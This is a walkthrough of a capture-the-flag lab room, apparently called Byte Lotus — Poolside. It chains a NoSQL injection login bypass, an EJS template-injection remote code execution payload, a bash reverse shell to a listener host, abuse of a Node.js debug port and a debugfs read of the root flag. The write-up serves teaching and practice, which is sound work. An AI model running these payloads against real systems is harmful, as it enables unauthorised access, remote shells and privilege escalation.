# Byte Lotus — Poolside (Do Not Disturb) Full Walkthrough

## Summary

This is a medium-difficulty Boot2Root room covering four key vulnerabilities: login bypass via **NoSQL injection** → **EJS SSTI** for RCE → **Node.js `--inspect` debug port** for lateral movement → **`disk` group** + `debugfs` to read the root flag. The final shell is as user `poolside`; the root flag is read directly from disk via the `disk` group.

---

## 1. Reconnaissance

Scanning reveals two ports: `22 (SSH)` and `80 (Node.js/Express)`. Accessing port 80 shows the "Byte Lotus — Poolside" login page. The `/staff` endpoint returns `403`, indicating authentication is required for the privileged area.

---

## 2. NoSQL Injection + Accessing `/staff` via Burp Suite

**Step 1: Intercept the login request**

Configure your browser proxy to Burp Suite. On the Byte Lotus login page, enter any username and password and click sign in. Intercept the `POST /login` request in Burp Proxy.

**Step 2: Modify to NoSQL injection**

Change the request body to:

    username=attendant&password[$ne]=x

Send the request (`Forward` or `Send` in Repeater). The server returns `302 Found` with `Location: /staff`, and the response header contains `Set-Cookie: connect.sid=...` — this is the staff (`attendant`) session cookie.

**Step 3: Use "Request in browser" in Burp**

In HTTP History or Repeater, find the `POST /login` request (or create a `GET /staff`), right-click → **"Request in browser"** → select **"In original session"**.

Burp generates a URL and copies it to your clipboard. Open this URL in the browser configured to proxy through Burp, and you will land directly on the `/staff` page (Cabana Desk) with `attendant` privileges, without manually copying cookies.

> **Why "In original session"**: this option uses the cookie from the original request to resend it, ensuring you log in with the exact `attendant` session you just obtained via injection. "In current session" uses the current browser cookie, which may result in a different session.

Once on the Cabana Desk page, proceed to the next step.

---

## 3. EJS SSTI for RCE (user flag)

The `/staff` page contains a "Confirmation template" feature that explicitly indicates an EJS template engine. Entering `<%= 7*7 %>` returns `49`, confirming SSTI. Using `process.mainModule.require` bypasses scope restrictions and executes system commands:

    # Verify command execution
    curl -s -b cookies.txt -X POST http://<IP>/staff/preview \
      --data-urlencode 'template=<%= process.mainModule.require("child_process").execSync("id").toString() %>'

    # Read user flag
    curl -s -b cookies.txt -X POST http://<IP>/staff/preview \
      --data-urlencode 'template=<%= process.mainModule.require("child_process").execSync("cat /home/poolside/user.txt").toString() %>'

The shell runs as user `poolside`. The user flag is in `/home/poolside/user.txt`.

### Obtaining a reverse shell (optional)

    # Local
    nc -lvnp 4444

    # Payload (URL encoding required, as & will be truncated as a form field separator)
    <%= process.mainModule.require('child_process').execSync('bash -c "bash -i >& /dev/tcp/<LHOST>/4444 0>&1"') %>

After obtaining the shell, upgrade it with `python3 -c 'import pty; pty.spawn("/bin/bash")'`.

---

## 4. Lateral Movement: Node.js `--inspect`

In the `poolside` shell, process inspection reveals:

    pipelinesvc   node --inspect=127.0.0.1:9229 processor.js

The debug port is bound only to localhost, but since you are already on the host, you can connect to it. Method one: use the built-in `node inspect`:

    node inspect 127.0.0.1:9229

In the `debug>` console, execute:

    exec("process.mainModule.require('child_process').execSync('id').toString()")

The output confirms `uid=995(pipelinesvc) groups=995(pipelinesvc),6(disk)`.

> If `node inspect` does not work, you can use the Chrome DevTools Protocol (WebSocket + `Runtime.evaluate`) or a ready-made `node-inspector-rce` script.

---

## 5. Privilege Escalation via the `disk` Group (root flag)

`pipelinesvc` is a member of the `disk` group, which grants read/write access to block devices, bypassing file system permission checks. In the `debug>` session, use `debugfs` to read the root flag directly:

    exec("process.mainModule.require('child_process').execSync(\"debugfs -R 'cat /root/root.txt' /dev/nvme0n1p1\").toString()")

Confirm the disk device via `lsblk` or `df` (typically `/dev/nvme0n1p1` in this room).

---

## Key Takeaways

| Stage | Vulnerability | Result |
|-------|---------------|--------|
| 1 | NoSQL injection (`$ne`) | Login bypass → staff privileges |
| 2 | EJS SSTI | RCE → user `poolside` |
| 3 | Unauthenticated `--inspect` | Lateral movement → `pipelinesvc` |
| 4 | `disk` group membership | `debugfs` reads root flag |
